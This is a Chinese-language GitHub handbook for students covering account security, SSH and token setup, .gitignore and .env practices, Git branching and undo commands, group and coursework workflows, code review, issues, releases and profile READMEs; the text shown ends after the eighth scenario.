# GitHub 操作手册（学生版）

> **面向对象**：第一次系统使用 GitHub 做课程作业、小组项目或个人作品集的学生。
> **手册目标**：让学生不仅"能把代码传上去"，而是能**规范地管理代码、协作开发、并且不泄露密钥与隐私**。
> **版本**：2026-10 · 适用于 GitHub Free / GitHub Education（已验证学生）账户
> **前置**：会使用命令行基础操作（cd / ls / mkdir）。Windows 用户可用 Git Bash。

---

## 目录

- [第 0 部分 如何使用本手册](#第-0-部分-如何使用本手册)
- [第 1 部分 基础准备（一次性，约 1 小时）](#第-1-部分-基础准备)
- [第 2 部分 Git 核心工作流](#第-2-部分-git-核心工作流)
- [第 3 部分 十个典型场景实操](#第-3-部分-十个典型场景实操)
- [第 4 部分 安全与隐私（重点）](#第-4-部分-安全与隐私)
- [第 5 部分 常见问题排查](#第-5-部分-常见问题排查)
- [第 6 部分 命令速查表](#第-6-部分-命令速查表)
- [附录 模板与清单](#附录模板与清单)

---

# 第 0 部分 如何使用本手册

## 0.1 三条主线：你是哪一种？

Git 的用法因场景而异。**先确认你属于哪一类，后面的章节取舍就清楚了。**

| 你是 | 典型场景 | 必读章节 |
|---|---|---|
| **A 类 · 个人开发者** | 课程大作业、毕业设计、个人项目、练手仓库 | 第 1、2 部分 + 第 3 章场景 1、7、8 + 第 4 部分 + 第 6 部分 |
| **B 类 · 小组作业成员** | 3~5 人组队做课程/竞赛项目 | 第 1、2 部分 + 第 3 章场景 2、5、6、9 + 第 4 部分 + 第 6 部分 |
| **C 类 · 开源贡献者** | 给别人的仓库提 PR、修 bug、做贡献 | 第 3 章场景 3、5 + 第 4.1/4.2/4.5/4.6 节 |
| **D 类 · 教师/助教** | 布置作业、收作业、批改、开设组织 | 第 3 章场景 4、9 + 附录 F（安全自检清单） |

## 0.2 术语速览

| 术语 | 一句话解释 |
|---|---|
| **仓库 Repository（repo）** | 一个项目的家，存放全部代码和版本历史 |
| **提交 Commit** | 一次有说明的存档点，记录"改了什么、为什么" |
| **分支 Branch** | 一条独立的开发线，互不干扰 |
| **合并 Merge** | 把一条分支的改动并入另一条 |
| **远程仓库 Remote** | GitHub 上的那个仓库，本地通过它同步 |
| **拉取 Pull Request（PR）** | "我改好了，请审查后合并进主分支" |
| **Issue** | 任务单 / 缺陷单 / 想法，可被检索和讨论 |
| **Fork** | 把别人的仓库复制一份到你自己名下，用来贡献代码 |
| **.gitignore** | 声明"哪些文件不要提交"的清单文件 |
| **Token（PAT）** | 用密码替代的个人访问令牌，可精细授权、可随时吊销 |

## 0.3 三条铁律

> 1. **不提交密钥和隐私数据**——一旦推到公开仓库，几分钟内就可能被自动化爬虫抓走，删除也救不回来。
> 2. **不在 `main` 分支直接写代码**——永远开分支，通过 PR 合并。
> 3. **提交前问自己"这行改动值得单独存一个档吗"**——不值得就合并提交。历史质量决定协作质量。

---

# 第 1 部分 基础准备

## 1.1 注册账号与安全基线

前往 <https://github.com/join> 注册。**注册时请注意：**

- **用户名（Username）一旦注册不可更改**，是别人对你的永久称呼。想清楚再用（建议 `拼音` 或 `名.姓` 形式）。
- **注册邮箱**建议单独准备一个不用于其他场合的邮箱，降低被爬取关联的风险。
- **不要用 QQ 号 / 手机号做公开用户名**。

### 【必须完成】账号安全三件套（5 分钟）

打开 <https://github.com/settings> 依次设置：

**① 开启两步验证（2FA）——最重要的一项**

```
Settings → Password and authentication → Two-factor authentication
推荐方式：Authenticator App（验证器 APP，如 Microsoft Authenticator / 1Password）
备选：Security key（硬件密钥，最安全但需购买）/ SMS（最弱，仅作兜底）
```

> **为什么必须开**：GitHub 账号一旦被爆破，攻击者可用你的身份推送恶意代码。你的同学、同事会从"你"那里收到代码，这是最典型的供应链攻击入口。

**② 配置 SSH 密钥（推荐）或 PAT（二选一）**

见 1.5 节。

**③ 隐藏私人邮箱**

```
Settings → Emails
✅ 勾选 "Keep my email addresses private"
✅ 添加一个 noreply 邮箱（GitHub 会自动提供，形如 12345678+用户名@users.noreply.github.com）
✅ 设置为 Primary email address
```

**效果**：之后你所有 commit 的作者邮箱都显示为 `12345678+用户名@users.noreply.github.com`，真实邮箱不出现在公开仓库里。**这一步能挡掉绝大多数的邮箱爬取。**

## 1.2 申请 GitHub Education（强烈建议）

学生身份可免费获得 **GitHub Pro**，这是本手册多处功能的解锁前提。

**申请入口**：<https://github.com/settings/education/benefits>

**需要提供**：学校邮箱（`.edu.cn` / `.edu`）+ 在读证明（学信网报告、录取通知书、学生证照片等）。

**已验证学生可获得（截至 2026 年的公开信息）**：

| 权益 | 内容 |
|---|---|
| GitHub Pro | 免费（个人与私有仓库的高级协作功能） |
| GitHub Actions | 每月 3,000 分钟 |
| GitHub Codespaces | 每月 180 核时，20 GB 存储 |
| GitHub Packages | 2 GB |
| Copilot Student | AI 编程助手（额度与模型选择受限，详见官方说明） |
| Student Developer Pack | 数十家合作厂商的免费额度 |

> **关键**：GitHub Pro 解锁了**私有仓库的分支保护规则（Rulesets / Branch protection）**，这是 4.3 节推荐的安全配置之一。免费账户只在**公开仓库**上能用。

> **提醒**：Copilot 等 AI 工具的权益范围和使用政策调整较频繁，请以 <https://github.com/settings/education/benefits> 页面实际显示为准。使用 AI 生成代码时，务必遵守课程和学校的学术诚信规定（见 4.6 节）。

## 1.3 理解 Git 与 GitHub 的关系

```
你的电脑                                     GitHub
┌──────────────────────────┐                 ┌─────────────────────┐
│  工作区 (Working Dir)     │                 │                     │
│  你正在编辑的文件          │   git push      │   远程仓库           │
│         ↓ git add        │ ──────────────→  │   （云端备份 +       │
│  暂存区 (Staging Area)    │                 │     协作 + 版本历史）│
│         ↓ git commit     │ ←────────────── │                     │
│  本地仓库 (.git 目录)     │   git fetch     │                     │
│  完整版本历史              │   git pull      │                     │
└──────────────────────────┘                 └─────────────────────┘
```

**必须理解的两件事**：

1. **本地仓库和远程仓库是两个独立副本**。`git commit` 只影响本地；必须 `git push` 才上传。
2. **提交是本地行为，push 才是网络行为**。可以先在本地提交十几次，最后一次性 push。

## 1.4 安装与全局配置

### 安装

| 系统 | 安装方式 |
|---|---|
| macOS | `brew install git gh` 或安装 Xcode Command Line Tools |
| Windows | 官网下载 Git for Windows + GitHub CLI |
| Linux | `sudo apt install git gh` |

### 首次配置（每台电脑执行一次）

```bash
# 1. 身份信息（会写进每一次提交，务必用真实可联系的名字）
git config --global user.name "Zhang San"
git config --global user.email "12345678+zhangsan@users.noreply.github.com"

# 2. 默认主分支命名
git config --global init.defaultBranch main

# 3. 让终端更友好
git config --global color.ui auto
git config --global pull.rebase true      # pull 时用 rebase，历史更整洁

# 4. 换行符设置（跨平台协作必设）
git config --global core.autocrlf input   # macOS / Linux
git config --global core.autocrlf true    # Windows

# 查看当前配置
git config --global --list
```

> ⚠️ **务必统一换行符策略**，否则 Windows 与 macOS/Linux 互相提交时，每个文件都会显示"整个文件被修改"，极难 Code Review。

## 1.5 身份认证：三种方式，选一种

### 方案 A：SSH 密钥（推荐，一次配置，长期免密）

```bash
# 1. 生成密钥（ED25519 算法，GitHub 已全面支持）
ssh-keygen -t ed25519 -C "your_email@example.com"

# 一路回车即可，默认路径 ~/.ssh/id_ed25519
# 若提示设置 passphrase（口令），建议设置——即使私钥泄露，没有口令也用不了

# 2. 复制公钥内容到剪贴板
#    macOS:
pbcopy < ~/.ssh/id_ed25519.pub
#    Windows (Git Bash):
cat ~/.ssh/id_ed25519.pub | clip
#    Linux:
cat ~/.ssh/id_ed25519.pub

# 3. 粘贴到 GitHub
#    https://github.com/settings/keys → New SSH key → Title 随意 → Key 粘贴 → Add

# 4. 测试
ssh -T git@github.com
# 成功会看到：Hi <你的用户名>! You've successfully authenticated...
```

**推荐配置多把密钥分别用于不同项目**，万一泄露可单独吊销：

```bash
# ~/.ssh/config
Host github-personal
  HostName github.com
  User git
  IdentityFile ~/.ssh/id_ed25519_personal

Host github-school
  HostName github.com
  User git
  IdentityFile ~/.ssh/id_ed25519_school
```

**管理密钥的入口**：<https://github.com/settings/keys> —— 看到不认识的密钥或怀疑泄露，**立刻删除**。

### 方案 B：HTTPS + 个人访问令牌（PAT）

1. <https://github.com/settings/tokens> → `Generate new token (classic)` 或 `Fine-grained tokens`
2. **权限范围只勾你真正需要的**。见下表。

| 用途 | 建议权限 |
|---|---|
| 只是 pull/push 自己的仓库 | `repo`（私有）或 `public_repo`（公开），**不要多给** |
| 只想 clone 公开仓库 | **不给任何 scope** |
| 自动化脚本 | Fine-grained token，限定 Specific repositories |

3. Token **只在创建时显示一次**，请复制保存到密码管理器，不要存在便签或聊天记录里。
4. 之后用 Token 代替密码登录。

> ⚠️ **Token 等同于密码。** 不要截图发群里，不要写进代码，不要提交到仓库。

### 方案 C：GitHub CLI（体验最佳，强烈推荐）

```bash
brew install gh          # 安装
gh auth login            # 交互式登录，自动完成 SSH/PAT 配置
gh auth status           # 查看当前登录状态
gh repo create           # 创建仓库并关联远程
gh pr create             # 创建 PR
gh pr merge              # 合并 PR
gh repo clone            # 克隆仓库
gh secret set KEY        # 设置 Actions Secret
```

**课后作业提交**用 `gh` 极其方便：

```bash
gh repo create 课程作业-学号-姓名 --private --source=. --push
```

> **如果你想要最省心的体验：直接用 `gh auth login`。** 它会引导你完成全部配置。

## 1.6 第一道防线：.gitignore 与 .env.example

**在写第一行代码之前**先建立这两个文件。完整模板见 [附录 B](#附录-b-gitignore-模板)，此处说明原理：

### `.gitignore` —— 声明不该进仓库的东西

```gitignore
# 环境变量与密钥（最高优先级）
.env
.env.local
*.pem
*.key
secrets/

# Python
__pycache__/
*.pyc
.venv/
venv/

# Node
node_modules/
dist/

# 数据与模型（体积大，且常含敏感数据）
*.csv
*.parquet
data/
*.db
*.sqlite3

# IDE / 系统
.vscode/
.idea/
.DS_Store
Thumbs.db
```

### `.env.example` —— 提供"配置清单"而非"配置内容"

**错误做法**（提交 `.env`，泄露密钥）：
```
# .env  ← 千万不要提交这个文件
DB_PASSWORD=SuperSecret123
API_KEY=sk-live-abc123xyz
```

**正确做法**（提交 `.env.example`，只留占位符）：
```bash
# .env.example  ← 提交这个
DB_PASSWORD=
API_KEY=
DATABASE_URL=postgresql://user:password@localhost:5432/mydb
```

代码里读取配置：
```python
import os
from dotenv import load_dotenv

load_dotenv()                        # 读取本地 .env
db_password = os.getenv("DB_PASSWORD")  # 从环境变量获取，不硬编码
```

**在 README 里说明**：
```markdown
## 本地运行
1. 复制配置文件：`cp .env.example .env`
2. 填入你自己的密钥（不要提交 .env）
3. 运行：`python main.py`
```

> 📌 **判定标准**：`.env` 永远不提交；`.env.example` 永远提交。这是一个不需要思考的规则。

---

# 第 2 部分 Git 核心工作流

## 2.1 提交：把改动存档

### 基本流程

```bash
git status                  # 看当前状态（最常用命令）
git add <文件名>            # 挑选要暂存的改动
git add -p                  # 逐块暂存（推荐：把不相关的改动拆开）
git diff                    # 看未暂存的改动
git diff --staged           # 看已暂存、准备提交的改动
git commit -m "提交信息"
```

### `git add -p` 逐块暂存：新手最容易忽略的实用技巧

改了一个文件里的三处内容，但只有两处属于本次提交？用 `add -p` 交互式选择：

```
$ git add -p
diff --git a/app.py b/app.py
@@ -10,6 +10,7 @@
+    # 修复空指针异常      ← 输入 y 加入本次提交
 if not user:
+    return None          ← 输入 n 留到下次提交
     raise Error()
```

**强烈建议**：养成这个习惯，Code Review 的体验会有天壤之别。

### 提交信息规范

采用 **Conventional Commits**（约定式提交），格式：

```
<类型>(<范围>): <简短描述>

<正文：为什么这样改>

<脚注：关联 issue 等>
```

**类型**：

| 类型 | 用途 | 示例 |
|---|---|---|
| `feat` | 新功能 | `feat(user): 增加密码重置功能` |
| `fix` | 修复缺陷 | `fix(login): 修复空指针异常导致的 500 错误` |
| `docs` | 文档 | `docs: 补充部署说明` |
| `style` | 格式（不影响逻辑） | `style: 用 black 统一代码格式` |
| `refactor` | 重构 | `refactor: 拆分过长的用户服务类` |
| `test` | 测试 | `test: 补充用户模块单元测试` |
| `chore` | 杂项 | `chore: 更新依赖到 v2.1.0` |
| `perf` | 性能 | `perf: 用索引优化查询耗时` |
| `build` | 构建系统 | `build: 切换到 uv 管理依赖` |
| `ci` | CI 配置 | `ci: 增加 PR 自动化测试` |

**好提交信息的三条标准**：

✅ `fix(db): 修复并发写入时连接池耗尽的问题`
❌ `fix bug`
❌ `修改了一下`

**进阶技巧**：用 `git log --oneline --graph` 回看历史是否清晰。

## 2.2 分支策略

### 命名规范

| 类型 | 命名格式 | 示例 |
|---|---|---|
| 功能分支 | `feature/<功能名>` | `feature/user-login` |
| 缺陷修复 | `fix/<问题>` | `fix/null-pointer` |
| 紧急修复 | `hotfix/<问题>` | `hotfix/payment-crash` |
| 发布分支 | `release/<版本>` | `release/v1.2.0` |

**分支名用小写 + 短横线**，不要用中文、空格、`feature/#1`。

### 标准分支工作流

```bash
# 1. 从最新的 main 切出新分支
git switch main
git pull                          # 先确保本地 main 是最新的
git switch -c feature/user-login  # 创建并切换（-c = create）

# 2. 开发...提交若干次...

# 3. 推送新分支到 GitHub
git push -u origin feature/user-login
#    ↑ -u 建立追踪关系，之后只需 git push

# 4. 在 GitHub 网页上点 "Compare & pull request"，创建 PR
#    或命令行：gh pr create --fill

# 5. 等待审查 + CI 通过后合并

# 6. 清理
git switch main
git pull
git branch -d feature/user-login   # 删本地分支
git push origin --delete feature/user-login  # 删远端分支
```

> **关键命令区别**：
> - `git branch` = 列分支
> - `git switch -c x` = 建并切过去（推荐，比 `git checkout -b` 更清晰）
> - `git merge x` = 把 x 合进来（会改写当前分支历史）
> - `git rebase x` = 把当前分支"搬到" x 之上（重写当前分支历史）

### 分支保护（推荐配置）

进入仓库 `Settings → Rules → Rulesets`（或 `Settings → Branches → Branch protection rules`）：

**`main` 分支规则建议**：

| 设置项 | 建议值 | 原因 |
|---|---|---|
| Require a pull request before merging | ✅ 开启 | 禁止直接 push，强制审查 |
| Require approvals | 1（小组≥3 人时设 2） | 至少一个人为你的代码负责 |
| Require review from Code Owners | ✅（见附录 E） | 指定模块必须由指定人审 |
| Dismiss stale pull request approvals | ✅ 开启 | PR 有新提交时，旧批准自动失效 |
| Require status checks to pass | ✅（有 CI 时） | 测试不过不许合并 |
| Block force pushes | ✅ 开启 | 禁止 `git push -f` 覆盖历史 |
| Restrict deletions | ✅ 开启 | 禁止删除 `main` |
| Restrict who can push | 按需 | 只允许特定人直接推 |

> **可用性提示**（已核对 GitHub 官方文档）：Rulesets 和分支保护在 **GitHub Free 账户的公开仓库**上可用；**私有仓库**需要 **GitHub Pro 及以上**。已验证的学生拥有免费 Pro，因此私有仓库也能配置。

> **单人物项目注意**：如果只有你一个人且要求"必须 PR 合并"，你必须开两个账号或临时关闭规则。个人仓库建议只开"禁止 force push + 禁止删除"。

## 2.3 与远程同步

```bash
git fetch origin              # 只下载，不修改你的工作区（安全）
git pull                      # = fetch + merge（或 rebase，若已按 1.4 配置）

# 日常推荐流程
git switch main
git pull                      # 先同步主分支
git switch -c feature/xxx
#   ...开发...
git push -u origin feature/xxx
```

### 冲突解决（必考技能）

当两人改了同一文件的同一处：

```bash
git merge feature/other
# CONFLICT (content): Merge conflict in app.py

# 打开文件，看到冲突标记：
<<<<<<< HEAD
    print("版本A：主分支的代码")
=======
    print("版本B：对方分支的代码")
>>>>>>> feature/other

# 手动编辑成正确的代码，删除 <<<<<<< ======= >>>>>>> 三行标记

git add app.py
git commit        # 冲突解决后提交信息里 Git 会自动带上冲突说明
```

**冲突处理原则**：
- 读懂双方意图，**人工判断**保留哪一段或如何合并，不要盲选 `--ours` / `--theirs`
- 合并后**必须运行测试**确认没破坏功能
- 提交信息写清楚"如何解决了冲突"

**预防冲突的习惯**：
- 分支存活时间尽量短（1~3 天），不要开一个月的长期分支
- 每天开工前先 `git pull`
- 不同人避免同时改同一个文件的不同区域（PR 还没合就开新分支会导致反复冲突）

## 2.4 撤销与救回

**这是新手最常翻车的地方。记住这张表：**

| 我想撤销 | 命令 | 是否影响已推送的历史 |
|---|---|---|
| 撤销工作区的修改（未 add） | `git restore <文件>` | 否 |
| 取消暂存 | `git restore --staged <文件>` | 否 |
| 修改最后一次提交信息 | `git commit --amend -m "新信息"` | 是（未 push 时安全） |
| 补文件进最后一次提交 | `git add <文件> && git commit --amend --no-edit` | 是（未 push 时安全） |
| 撤销最后一次提交，保留改动 | `git reset --soft HEAD~1` | 是 |
| 撤销最后一次提交，改动进暂存区 | `git reset HEAD~1` | 是 |
| 撤销最后一次提交，改动丢弃 | `git reset --hard HEAD~1` | 是 ⚠️ |
| **撤销已推送的提交（多人协作必用）** | `git revert <commit哈希>` | 否（新增反向提交） |
| 找回误删的分支/提交 | `git reflog` → `git reset --hard <哈希>` | — |

### 关键原则

> **已推送到 GitHub 的提交，永远用 `revert` 撤销，绝不用 `reset`。**
>
> `reset` 会改写历史，导致你和其他人的仓库"分叉"，协作者 pull 时会报错。`revert` 是创建一个新提交来抵消旧提交，对所有人安全。

### 万能后悔药：`git reflog`

Git 记录了你所有的 HEAD 移动。只要提交过（哪怕被 reset 掉），90 天内通常都能找回：

```bash
git reflog
# a1b2c3d HEAD@{0}: reset: moving back to HEAD~1
# e4f5g6h HEAD@{1}: commit: 修复了那个致命 bug    ← 找到了
# ...

git reset --hard e4f5g6h    # 回到那个提交
```

**这是新手最值得先学会的救命命令。**

## 2.5 工作区状态速查

```bash
git status -sb          # 简洁状态 + 分支跟踪信息（最常用）

# 输出含义：
# ## main...origin/main [ahead 2]     ← 本地领先远端 2 个提交
# M  app.py                           ← 已暂存的修改
#  M app.py                           ← 未暂存的修改
#  ?? notes.txt                       ← 未跟踪的新文件
# UU merge.txt                        ← 冲突未解决
```

**六个状态符号**：

| 符号 | 位置 | 含义 |
|---|---|---|
| `M` | 第一列 | 已 add（进入暂存区） |
| `M` | 第二列 | 已修改，未 add |
| `A` | 第一列 | 新文件已 add |
| `??` | — | 未跟踪文件 |
| `UU` | — | 冲突未解决 |
| `D` | — | 已删除 |

---

# 第 3 部分 十个典型场景实操

---

## 场景 1 个人项目从零开始（A 类必读）

**目标**：把本地一个项目变成一个有版本历史的 GitHub 仓库。

### 步骤

```bash
# ── 第 1 步：在 GitHub 上建空仓库
# 网页 → https://github.com/new
#   Repository name: my-first-project
#   可见性：作业/未发布 → 选 Private（私有）；开源作品 → 选 Public
#   ⚠️ 不要勾选 "Add a README"，避免冲突
#   点 Create repository

# ── 第 2 步：本地初始化并关联
cd ~/path/to/your/project

# 先建 .gitignore（见附录 B）
git init -b main
git add .
git commit -m "chore: 初始化项目骨架"

git remote add origin https://github.com/你的用户名/my-first-project.git
# 用 SSH 则为：git@github.com:你的用户名/my-first-project.git

git push -u origin main
```

### 建立第一个分支

```bash
git switch -c feature/第一个功能
# ...开发...
git add .
git commit -m "feat: 实现 XXX 功能"
git push -u origin feature/第一个功能
```

### 完善仓库门面

仓库是否专业，看这五样东西（模板见附录 A）：

```
my-first-project/
├── README.md          ← 项目说明（最重要，见 3.8）
├── LICENSE            ← 开源许可证
├── .gitignore         ← 忽略清单
├── CONTRIBUTING.md    ← 贡献指南（团队项目）
└── .github/
    ├── workflows/ci.yml   ← 自动化测试
    ├── ISSUE_TEMPLATE/    ← Issue 模板
    └── PULL_REQUEST_TEMPLATE.md  ← PR 模板
```

---

## 场景 2 小组作业协作（B 类必读）

**目标**：3~5 人分工协作，代码不互相覆盖，进度清晰可查。

### 两种协作模式

**模式一：邀请协作者（同一个仓库）——适合紧密协作的小组**

```bash
# 仓库创建者操作：
# Settings → Collaborators → Add people → 输入队友的 GitHub 用户名
```

权限选择：
- **Write**：可推送分支、创建 PR ✅（推荐给主力开发）
- **Triage**：只能管理 Issue 和 PR，不写代码
- **Read**：只看

队友本地首次拉取：
```bash
git clone git@github.com:组织名/仓库名.git
cd 仓库名
```

**模式二：Fork + PR——适合松散协作（课程作业常用）**

见 [场景 3](#场景-3-给别人的仓库贡献代码)。

### 小组协作约定（务必在项目开始时写进 CONTRIBUTING.md）

```markdown
# 协作约定

## 分支约定
- `main`：始终可运行，禁止直接 push
- `develop`：集成分支，功能合并到此
- `feature/<姓名>-<功能>`：个人功能分支
- 合并到 develop 前必须经至少 1 人 review

## 提交约定
- 遵循 Conventional Commits
- 一次提交只做一件事

## 每日要求
- 开工前：git pull
- 收工前：git push

## 分工登记（示例）
| 姓名 | 负责模块 | 负责分支前缀 |
|---|---|---|
| 张三 | 用户登录 | feature/zhangsan-login |
| 李四 | 数据看板 | feature/lisi-dashboard |
| 王五 | 部署脚本 | feature/wangwu-deploy |
```

### 团队节奏建议

1. **每天至少一次 pull**：降低冲突概率的性价比最高的习惯
2. **PR 里写清楚改了什么**：Reviewer 不用看 diff 猜意图
3. **短分支**：一个分支只做一个功能，两天内合掉
4. **用 Issue 追踪任务**：每条任务开一个 Issue，PR 里写 `Closes #12`

---

## 场景 3 给别人的仓库贡献代码

**目标**：修复开源项目的一个 bug，提交一个规范的 PR。

### Fork → Clone → Branch → Commit → PR 完整流程

```bash
# ── 第 1 步：在 GitHub 网页上找到目标仓库，点右上角 "Fork"
#    仓库被复制到你的账号下，地址变成 github.com/你的用户名/仓库名

# ── 第 2 步：克隆你的 Fork
git clone https://github.com/你的用户名/仓库名.git
cd 仓库名

# ── 第 3 步：添加上游仓库（原作者的）
git remote add upstream https://github.com/原作者/仓库名.git
git remote -v
# origin    → 你的 fork
# upstream  → 原仓库

# ── 第 4 步：同步最新代码
git fetch upstream
git switch main
git merge upstream/main

# ── 第 5 步：创建修复分支（命名要能说明改了什么）
git switch -c fix/null-pointer-in-parser

# ── 第 6 步：修改代码并提交
# 先看一下项目有没有测试
ls tests/
pytest                      # 先跑一遍基线，确认改动前就是通过的

# ... 修改代码 ...

git add src/parser.py tests/test_parser.py
git commit -m "fix: 修复空输入时 parser 抛出空指针异常的问题

当输入为空字符串时，parse() 直接访问 input[0] 导致 IndexError。
增加空值检查并返回 None，同时补充单元测试。

Closes #123"

# ── 第 7 步：推送到你的 Fork
git push -u origin fix/null-pointer-in-parser

# ── 第 8 步：创建 PR
gh pr create --title "fix: 修复空输入时的空指针异常" --body "## 问题
...
## 原因
...
## 修改内容
...
## 测试
已添加单元测试 tests/test_parser.py::test_empty_input"
# 或在网页上 Compare & pull request
```

### PR 描述模板（让 Reviewer 30 秒看懂）

```markdown
## 问题描述
当前在 `parse()` 中，输入为空字符串时会抛出 IndexError，
导致 CLI 崩溃。

Closes #123

## 根本原因
`parse()` 第 12 行直接访问 `input[0]`，未做空值判断。

## 修改内容
- 增加空值检查，返回 `None`
- 补充 2 个单元测试

## 验证方式
- [x] 已运行 `pytest`，全部通过
- [x] 已在本地复现原问题并确认修复
- [x] 未改动任何无关代码

## 检查清单
- [x] 代码已通过 linter
- [x] 提交信息符合规范
- [x] 没有提交无关改动
```

### 贡献开源的礼仪（Code of Conduct）

- **一次 PR 只做一件事**。混着改格式 + 加功能 + 升级依赖的 PR 会被拒。
- **先开 Issue 再动手**：大改动（新增模块、破坏性变更）务必先沟通，避免白干。
- **遵守项目风格**：跑它自己的 linter / formatter，不要用自己的偏好。
- **礼貌**：Reviewer 提修改意见是帮你，不是挑刺。
- **许可**：向他人仓库贡献代码，默认即表示你同意该项目许可证。

---

## 场景 4 课程作业提交与批改（D 类必读）

### 模式 A：教师建模板仓库，学生 Fork（推荐）

**教师准备**：

```bash
gh repo create 课程名-作业n-模板 --template true
# 加入：README.md（作业要求）、.gitignore（预置）、tests/（统一测试）
# Settings → General → Features → 勾选 Template repository
```

**学生操作**：

```bash
gh repo fork 课程名-作业n-模板 --clone=true
# 网页版：在模板仓库点 "Use this template" 或 "Fork"

cd 作业n-我的实现
# ... 写作业 ...
git switch -c submission
git commit -m "feat: 完成作业要求 1-5"
git push -u origin submission

# 在自己 fork 的仓库里开 PR：submission → 上游 main
# 网页：Pull requests → New pull request → base 选上游仓库
```

**教师批改**：仓库的 `Pull requests` 标签页能看到所有学生的提交，逐个 Review 并留下行内评论。

### 模式 B：教师建私有仓库，学生作为协作者

```bash
gh repo create 课程名-作业n --private
# Settings → Collaborators → 批量添加（粘贴多人用户名，空格分隔）
```

**推荐在仓库中提供自动化校验工作流**（见场景 9），让学生 push 后自动看到测试结果。

### 模式 C：GitHub Classroom（多人课程的最优解）

```
教师 → https://classroom.github.com 建课程与作业
     → 邀请学生加入组织
     → 创建作业（可自动克隆模板、自动开 Issue、自动跑测试）

学生 → 加入组织 → 接受作业 → 网页直接 Codespaces 打开 → 完成 → 提交
```

**GitHub Classroom 的优势**：作业隔离、自动批改、学生无需配置本地环境（用 Codespaces）。**学校已加入 Campus Program 的，直接联系信息中心开通。**

### 学术诚信提醒（教师须在 README 中明确）

```markdown
## 学术诚信
1. 本仓库的提交历史将作为过程性评估依据。
2. **禁止提交他人代码**。使用开源代码须在 README 的"致谢"部分注明来源与许可证。
3. **禁止提交密钥、真实数据、他人个人信息**（详见第 4 部分）。
4. 使用 AI 辅助工具时，须在 README 的 "AI 使用声明" 段落中说明使用范围。
5. 抄袭一经发现，按课程规定处理。
```

---

## 场景 5 Code Review 代码评审

### 如何写一个好的 Review

**用分级评论**（GitHub 支持三种 Review 结论）：

| 按钮 | 含义 | 使用场景 |
|---|---|---|
| **Comment** | 只是讨论，不表态 | 提问、建议、可选优化 |
| **Approve** | 同意合并 | 确认没问题 |
| **Request changes** | 必须修改 | 有 bug、安全问题、风格严重偏离 |

**Review 的三层结构**：

```markdown
🔴 必须修改（阻塞合并）
- 第 42 行：`get_user()` 未处理 None，`user["name"]` 会抛 TypeError
- `API_KEY` 硬编码在第 15 行，请改用环境变量

🟡 建议改进（不阻塞）
- 第 88 行的 for 循环可用列表推导式简化
- 这个函数职责过多（Fetch + 解析 + 缓存），建议拆分

🟢 做得好的地方
- 测试覆盖率不错，关键分支都有覆盖
- 变量命名清晰
```

### 作为提交者，收到 Review 后

1. **不要立刻反驳，先理解**。Reviewer 可能没看到你脑子里的上下文。
2. 有疑问就在对应行下回复，讨论清楚。
3. 修改后 push 到原分支，PR 自动更新，**不需要重新开 PR**。
4. 若 Reviewer 要求修改而你不认同，礼貌说明理由，保持开放。
5. 讨论僵持不下时，请课程教师或资深同学仲裁。

### 行内评论的使用

在 PR 的 Files Changed 视图，点行号左侧 `+` 号即可针对**具体某一行**评论。定位准确比笼统的"代码有问题"高效十倍。

---

## 场景 6 Issue 与项目管理

### Issue 的基本用法

```bash
gh issue create --title "登录页在移动端布局错乱" \
                --body "## 复现步骤
1. 用手机浏览器打开 /login
2. ...

## 期望行为
...

## 实际行为
...

## 环境
Chrome 131 / Android"
```

### Issue 模板

`.github/ISSUE_TEMPLATE/bug_report.md`：

```markdown
---
name: Bug 报告
about: 报告一个缺陷
labels: bug
---

## 环境
- 系统：
- 浏览器/版本：
- Python/Node 版本：

## 复现步骤
1.
2.
3.

## 期望行为

## 实际行为

## 截图或日志
```

### 标签（Label）与里程碑（Milestone）

| 功能 | 用途 |
|---|---|
| `Labels` | 分类：`bug` / `enhancement` / `good first issue` / `help wanted` |
| `Milestone` | 版本进度：把 Issue 归入 v1.0、v1.1 |
| `Projects` | 看板视图：To Do → In Progress → Done |

**给开源项目贡献时的隐藏福利**：搜索标签 `good first issue` 和 `help wanted`——这些是维护者**明确标注希望有人来做**的任务，是最佳入门点。

```bash
gh issue list --label "good first issue" --limit 20
```

---

## 场景 7 版本发布与 Tag

### 语义化版本（SemVer）

```
v主版本.次版本.修订版本
│      │      │      └─ 修订号：修 bug，不破坏兼容  (1.0.0 → 1.0.1)
│      │      └──────── 次版本：加功能，向前兼容    (1.0.0 → 1.1.0)
│      └─────────────── 主版本：破坏性变更        (1.0.0 → 2.0.0)
```

### 打标签

```bash
git switch main
git pull
git tag -a v1.0.0 -m "第一个正式版本：完成用户模块和部署脚本"
git push origin v1.0.0
```

### 在 GitHub 上创建 Release

```bash
gh release create v1.0.0 --title "v1.0.0 首个正式版" --notes "## 新增
- 用户注册登录
- 数据导入导出

## 修复
- 修复移动端布局错乱

## 升级注意
需重新执行初始化脚本 `bash setup.sh`"
```

网页路径：`Releases` → `Draft a new release` → 选择已有 Tag 或新建 → 填写说明 → 发布。

**好的 Release 说明应该包含**：新增功能、修复内容、破坏性变更及迁移步骤、致谢贡献者。

> 配合 `CHANGELOG.md` 效果更好。可用 [Keep a Changelog](https://keepachangelog.com/) 格式，或自动化工具 `auto-changelog`。

---

## 场景 8 作品集：Profile README 与个人主页

### Profile README（个人主页）

1. 建一个仓库，**仓库名必须与你的用户名完全相同**（如用户名 `zhangsan` → 仓库名 `zhangsan`）
2. 可见性设为 **Public**
3. 在根目录创建 `README.md`，该文件会显示在你的个人主页 https://github.com/你的用户名

```markdown
# Hi，我是 张三 👋

## 🎓 在读
上海某大学 · 计算机科学与技术 · 2024 级

## 🔧 技术栈
![Python](https://img.shields.io/badge/Python-3776AB?style=flat-square&logo=python&logoColor=white)
![Java](https://img.shields.io/badge/Java-ED8B00?style=flat-square&logo=openjdk&logoColor=white)
![React](https://img.shields.io/badge/React-61DAFB?style=flat-square&logo=react&logoColor=white)

## 📊 GitHub 统计
![GitHub Stats](https://github-readme-stats.vercel.app/api?username=你的用户名&show_icons=true&theme=default)
![Top Langs](https://github-readme-stats.vercel.app/api/top-langs/?username=你的用户名&layout=compact&theme=default)

## 📌 项目
| 项目 | 技术 | 说明 |
|---|---|---|
| 校园二手交易平台 | Spring Boot + Vue | 课程大作业 |
| 图像分割工具 | PyTorch | 个人研究 |

## 📫 联系我
- 邮箱：（用 GitHub noreply 或专门邮箱）
```

### 让项目被"看见"的实践

1. **README 配图**：架构图、截图、GIF 演示。README 决定一个仓库的打开率。
2. **置顶仓库（Pinned）**：个人主页右上角可 pin 最多 6 个仓库，把最好的放上去。
3. **写好 README 首屏**：一句话说清"这个项目是什么 + 解决什么问题"。
